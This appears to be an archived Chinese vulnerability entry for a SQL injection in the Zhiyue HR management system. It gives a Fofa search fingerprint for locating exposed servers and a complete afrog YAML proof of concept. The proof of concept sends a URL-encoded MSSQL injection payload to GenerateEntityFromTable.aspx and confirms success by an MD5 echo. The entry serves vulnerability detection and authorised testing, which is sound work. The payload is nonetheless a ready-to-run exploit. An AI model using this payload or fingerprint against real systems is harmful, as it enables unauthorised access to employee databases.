---
title: 'zhiyuehr-generate-entityfromtable-sqli: 智跃人力资源管理系统存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 智跃人力资源管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhiyuehr-generate-entityfromtable-sqli.yaml
biupoc_url: https://poc.biu.life/ti/EkT9GZTXN9B2t4HuPWSYUaCa6JqvvjPbf02Sk-c9CN7w8Ch-aS6aznAhDkptOC6pOM8RNLVzyhr3cuEr1u4k3WtZf484XY0mQPNQtgTOKpXZ1hKgtiHp2oTUmpRVDhpDGhx15OciOe_E6Dgk68P4rd5VEmpi9Q
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E8%B7%83%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%99%BA%E8%B7%83%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FGenerateEntityFromTable.aspx%20SQL%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5470.html
- https://cn-sec.com/archives/2269222.html
- https://github.com/zan8in/wy876-POC
- https://www.ddpoc.com/poc/DVB-2023-5492.html
---

# zhiyuehr-generate-entityfromtable-sqli: 智跃人力资源管理系统存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EkT9GZTXN9B2t4HuPWSYUaCa6JqvvjPbf02Sk-c9CN7w8Ch-aS6aznAhDkptOC6pOM8RNLVzyhr3cuEr1u4k3WtZf484XY0mQPNQtgTOKpXZ1hKgtiHp2oTUmpRVDhpDGhx15OciOe_E6Dgk68P4rd5VEmpi9Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：智跃人力资源管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

智跃HR系统GenerateEntityFromTable处存在SQL注入漏洞。Fofa: body="ZY.LOGO.64.png"

## PoC

```yaml
id: zhiyuehr-generate-entityfromtable-sqli

info:
  name: 智跃人力资源管理系统存在SQL注入漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |
    智跃HR系统GenerateEntityFromTable处存在SQL注入漏洞。
    Fofa: body="ZY.LOGO.64.png"
  reference:
    - https://mp.weixin.qq.com/s/gn9tY5WPy39liSaWM0CU_A
  tags: zhiyue,hr,sqli
  created: 2023/12/04

set:
  r1: randomInt(10000, 99999)

rules:
  r0:
    request:
      method: GET
      path: /resource/utils/GenerateEntityFromTable.aspx?t=1%27%2B(SELECT%20CHAR(103)%2BCHAR(87)%2BCHAR(114)%2BCHAR(112)%20WHERE%201669%3D1669%20AND%206492%20IN%20(select%20SUBSTRING(sys.fn_sqlvarbasetostr(HASHBYTES(%27MD5%27,%27{{r1}}%27)),3,32)))%2B%27
    expression: |
      response.body.bcontains(bytes(md5(string(r1))))
expression: r0()
```

独立文件：[`pocs/2025/2025_zhiyuehr-generate-entityfromtable-sqli-智跃人力资源管理系统存在sql注入漏洞.yaml`](../../pocs/2025/2025_zhiyuehr-generate-entityfromtable-sqli-智跃人力资源管理系统存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zhiyuehr-generate-entityfromtable-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E8%B7%83%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E6%99%BA%E8%B7%83%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FGenerateEntityFromTable.aspx%20SQL%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5470.html
- https://cn-sec.com/archives/2269222.html
- https://github.com/zan8in/wy876-POC
- https://www.ddpoc.com/poc/DVB-2023-5492.html
